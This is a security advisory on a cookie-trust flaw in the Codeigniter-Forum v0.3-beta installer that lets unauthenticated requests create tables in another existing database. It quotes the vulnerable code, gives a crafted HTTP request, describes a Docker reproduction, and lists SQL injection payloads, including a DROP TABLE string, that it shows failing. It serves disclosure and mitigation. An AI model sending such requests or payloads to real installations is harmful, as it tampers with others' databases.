# Codeigniter-Forum v0.3-beta installer trusts `db_name` cookie and can create tables in an arbitrary existing database

Published: 2026-06-03

## Summary

Codeigniter-Forum v0.3-beta contains an installer vulnerability in the `tables_creation` step. The installer validates the POST parameter `db_name_cookie` but actually uses the cookie value `db_name` when selecting the target database for table creation.

If the installer is reachable and the configured database user has privileges on another existing schema, an unauthenticated attacker can cause the application to create forum tables in an unintended existing database.

This issue was initially suspected to be SQL injection because an untrusted cookie value reaches a raw SQL database-selection query. However, runtime verification with the real CodeIgniter `mysqli` driver showed that classic SQL injection payloads fail with MySQL syntax errors. The security impact is instead unauthorized database selection and unauthorized schema modification during installation.

## Affected version

- Project: `hedii/Codeigniter-Forum`
- Version: `v0.3-beta`
- Tag commit: `8349542aff00a6af8a17a6abad82676da35e1fe9`
- Repository: <https://github.com/hedii/Codeigniter-Forum>

## Vulnerability class

- `CWE-20` Improper Input Validation
- `CWE-565` Reliance on Cookies without Validation and Integrity Checking

## Root cause

The installer validates the POST field:

- `db_name_cookie`

but then uses:

- `$_COOKIE['db_name']`

Relevant code:

### `application/controllers/Install.php`

```php
$this->form_validation->set_rules(
    'db_name_cookie',
    'Database name',
    'trim|required|alpha_dash|max_length[64]'
);

$database_name = $_COOKIE['db_name'];

if ($this->install_model->create_tables($database_name) === true) {
    redirect('install/site_settings');
}
```

### `application/models/Install_model.php`

```php
public function create_tables($database_name) {
    $this->load->database();
    $this->load->dbforge();

    $this->db->query('USE ' . $database_name);
    $sql = "
        CREATE TABLE IF NOT EXISTS `ci_sessions` (
          `id` varchar(40) NOT NULL,
          `ip_address` varchar(45) NOT NULL,
          `timestamp` int(10) unsigned NOT NULL DEFAULT '0',
          `data` blob NOT NULL
        ) ENGINE=InnoDB DEFAULT CHARSET=utf8;
    ";
    if(!$this->db->query($sql)) {
        return false;
    }

    // ... repeated USE + CREATE TABLE calls for forums/options/posts/topics/users
}
```

## Security impact

This issue allows unauthorized integrity impact during installation. An attacker can cause the installer to create these application tables in an arbitrary existing database/schema accessible to the configured DB user:

- `ci_sessions`
- `forums`
- `options`
- `posts`
- `topics`
- `users`

In testing, the issue was successfully reproduced by directing the installer to the existing `mysql` schema. The installer then created all six application tables inside `mysql`.

## Preconditions

- The installer endpoint is still reachable.
- The attacker can send HTTP requests to the installer.
- The configured DB account has privileges on another existing schema.

## Tested environment

The issue was reproduced against the public `v0.3-beta` tag using:

- PHP 7.4
- MySQL 5.7
- CodeIgniter bundled with the project
- Real `CI_DB_mysqli_driver` runtime path

## Reproduction

### HTTP-level reproduction summary

1. Reach the installer `tables_creation` step.
2. Send a valid POST value such as `db_name_cookie=forum`.
3. Set a different cookie value such as `db_name=mysql`.
4. The application validates the POST field but uses the cookie value instead.
5. The installer executes `USE mysql` and then creates the application tables in the `mysql` schema.

Illustrative request:

```http
POST /index.php/install/tables_creation HTTP/1.1
Host: target.example
Cookie: db_name=mysql
Content-Type: application/x-www-form-urlencoded

db_name_cookie=forum
```

### PoC files in this repository

- `poc/runtime_impact.php`  
  Verifies the actual integrity impact by creating tables in an unintended schema.
- `poc/sqli_recheck.php`  
  Verifies that this issue should not be classified as general SQL injection.

### Example Docker setup

Use the following minimal environment to reproduce the issue with the official source tree:

#### `docker-compose.yml`

```yaml
services:
  db:
    image: mysql:5.7
    environment:
      MYSQL_ROOT_PASSWORD: root123
      MYSQL_DATABASE: forum
    ports:
      - "3307:3306"
  web:
    build: .
    ports:
      - "8091:80"
    volumes:
      - ../../targets/Codeigniter-Forum:/var/www/html
    depends_on:
      - db
```

#### `Dockerfile`

```dockerfile
FROM php:7.4-apache
RUN docker-php-ext-install mysqli
RUN a2enmod rewrite
```

### Running the PoC

After starting the environment:

```bash
docker compose up -d
docker cp poc/runtime_impact.php <web-container>:/tmp/runtime_impact.php
docker exec <web-container> php /tmp/runtime_impact.php
```

Expected output includes:

```text
before=0
create_tables(mysql)=OK
ci_sessions
forums
options
posts
topics
users
```

This shows that the installer logic can create application tables in the existing `mysql` schema.

## Why this is not SQL injection

The vulnerable code concatenates untrusted input into:

```php
$this->db->query('USE ' . $database_name);
```

Although this is unsafe design, testing with the real CodeIgniter `mysqli` driver showed that classic payloads fail:

- `v10_ok' UNION SELECT 1,2,3,4,5--`
- `v10_ok; SELECT user()`
- `v10_ok'; DROP TABLE users; --`
- `v10_ok OR 1=1#`

All of the above produced MySQL `1064` syntax errors when executed through the real `CI_DB_mysqli_driver` path.

The key security issue is:

- the validated POST value is ignored,
- a cookie value is trusted instead,
- and that value controls which database/schema receives the `CREATE TABLE` operations.

## Representative output from runtime verification

```text
=== VULN-10 recheck on real CI driver ===
Driver class: CI_DB_mysqli_driver
[create_tables(v10_ok)] OK
Tables created in v10_ok: 6
SQL => USE v10_ok' UNION SELECT 1,2,3,4,5--
[CI->db->query] FAIL errno=1064
SQL => USE v10_ok; SELECT user()
[CI->db->query] FAIL errno=1064
SQL => USE v10_ok'; DROP TABLE users; --
[CI->db->query] FAIL errno=1064
SQL => USE v10_ok OR 1=1#
[CI->db->query] FAIL errno=1064
SQL => USE mysql
[CI->db->query] OK
```

## Suggested CVE description

Codeigniter-Forum v0.3-beta allows an unauthenticated attacker to create application tables in an arbitrary existing database accessible to the configured DB user because the installer `tables_creation` step uses the `db_name` cookie instead of the validated `db_name_cookie` POST parameter.

## Suggested severity framing

This issue is best described as unauthorized integrity impact during installation, not as SQL injection.

## Mitigation

- Do not use `$_COOKIE['db_name']` for installer state.
- Use only a server-side value or the validated POST value.
- Disable or remove the installer after setup.
- Restrict the DB account to the intended schema only.

## References

- <https://github.com/hedii/Codeigniter-Forum>
- <https://github.com/hedii/Codeigniter-Forum/tree/v0.3-beta>
- <https://github.com/hedii/Codeigniter-Forum/blob/v0.3-beta/application/controllers/Install.php#L180-L200>
- <https://github.com/hedii/Codeigniter-Forum/blob/v0.3-beta/application/models/Install_model.php#L54-L76>
